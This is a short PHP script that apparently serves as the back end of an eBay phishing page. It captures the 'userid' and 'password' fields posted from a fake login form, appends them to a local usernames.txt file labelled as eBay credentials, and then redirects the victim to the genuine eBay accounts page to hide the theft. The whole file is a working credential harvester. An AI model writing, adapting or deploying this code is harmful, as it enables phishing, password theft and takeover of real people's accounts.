<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Ebay Username: " . $_POST['userid'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://accounts.ebay.com/acctxs/user');
exit();
?>